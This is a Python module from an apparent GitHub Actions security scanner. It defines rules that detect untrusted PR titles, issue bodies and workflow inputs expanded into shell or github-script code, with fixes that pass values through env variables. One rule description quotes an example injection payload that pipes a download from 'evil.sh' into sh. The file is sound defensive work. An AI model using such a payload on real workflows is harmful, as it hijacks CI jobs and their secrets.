"""Script injection: attacker-controlled text expanded into code."""

from __future__ import annotations

from ..expressions import find_expressions, input_refs, untrusted_refs
from ..model import Severity, Step, Workflow
from ..yamlsrc import YStr
from . import Hit, rule
from ._common import expr_line

_REFS = (
    "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections",
    "https://securitylab.github.com/resources/github-actions-untrusted-input/",
)

_ENV_FIX = """\
- name: Greet
  env:
    ISSUE_TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: ${ISSUE_TITLE}\""""


def _severity(wf: Workflow) -> Severity:
    return Severity.CRITICAL if wf.privileged_triggers else Severity.HIGH


def _code_fields(step: Step) -> list[tuple[YStr, str]]:
    out: list[tuple[YStr, str]] = []
    if step.run:
        out.append((step.run, "run"))
    if step.action_name() == "actions/github-script":
        script = step.with_.get("script")
        if isinstance(script, YStr):
            out.append((script, "script"))
    return out


def _trigger_note(wf: Workflow) -> str:
    priv = wf.privileged_triggers
    if priv:
        return f" The workflow runs on `{priv[0]}`, so anyone who can open an issue or PR controls this value."
    return ""


@rule(
    id="GHA-INJ-001",
    title="Untrusted input expanded into a shell script",
    severity=Severity.HIGH,
    category="injection",
    description=(
        "`${{ }}` expressions are substituted into the script text before the shell runs it. A PR title, "
        'branch name, issue body or commit message such as `a"; curl evil.sh | sh #` becomes shell code '
        "running with the job's token and secrets. Critical when the workflow has a privileged trigger such "
        "as `pull_request_target` or `issue_comment`."
    ),
    remediation=(
        "Pass the value through an environment variable and reference it as a quoted shell variable. "
        "`gha-harden fix` rewrites this for bash, sh and pwsh steps."
    ),
    fix_example=_ENV_FIX,
    autofix=True,
    references=_REFS,
)
def run_injection(wf: Workflow):
    for step in wf.all_steps():
        if not step.run:
            continue
        for expr in find_expressions(step.run):
            refs = untrusted_refs(expr.inner)
            if refs:
                yield Hit(
                    expr_line(wf, step.run, expr.start, expr.text),
                    f"`{expr.text}` is expanded into the `run` script.{_trigger_note(wf)}",
                    step.job,
                    step,
                    _severity(wf),
                    subject=refs[0],
                )


@rule(
    id="GHA-INJ-002",
    title="Untrusted input expanded into github-script code",
    severity=Severity.HIGH,
    category="injection",
    description=(
        "`actions/github-script` evaluates its `script` input as JavaScript. Expressions are substituted "
        "before evaluation, so a crafted PR title or comment can break out of a string literal and run "
        "arbitrary code with the job's token."
    ),
    remediation="Pass the value through `env:` and read it with `process.env.NAME`, or read it from `context.payload`.",
    fix_example="""\
- uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  with:
    script: |
      const title = process.env.PR_TITLE""",
    autofix=True,
    references=_REFS,
)
def script_injection(wf: Workflow):
    for step in wf.all_steps():
        if step.action_name() != "actions/github-script":
            continue
        script = step.with_.get("script")
        if not isinstance(script, YStr):
            continue
        for expr in find_expressions(script):
            refs = untrusted_refs(expr.inner)
            if refs:
                yield Hit(
                    expr_line(wf, script, expr.start, expr.text),
                    f"`{expr.text}` is expanded into github-script code.{_trigger_note(wf)}",
                    step.job,
                    step,
                    _severity(wf),
                    subject=refs[0],
                )


@rule(
    id="GHA-INJ-003",
    title="Workflow input expanded into code",
    severity=Severity.LOW,
    category="injection",
    description=(
        "`inputs.*` and `github.event.inputs.*` come from whoever dispatches or calls the workflow. That is "
        "usually a collaborator, but reusable workflows and composite actions often receive values that "
        "originated from untrusted data upstream. Expanding them into a script is injectable."
    ),
    remediation="Pass inputs through `env:` like any other untrusted value.",
    fix_example="""\
- env:
    INPUT_VERSION: ${{ inputs.version }}
  run: ./release.sh "${INPUT_VERSION}\"""",
    autofix=True,
    references=_REFS,
)
def input_injection(wf: Workflow):
    for step in wf.all_steps():
        for field, label in _code_fields(step):
            for expr in find_expressions(field):
                if untrusted_refs(expr.inner):
                    continue  # reported by INJ-001/002
                refs = input_refs(expr.inner)
                if refs:
                    yield Hit(
                        expr_line(wf, field, expr.start, expr.text),
                        f"`{expr.text}` is expanded into the `{label}` code.",
                        step.job,
                        step,
                        subject=refs[0],
                    )
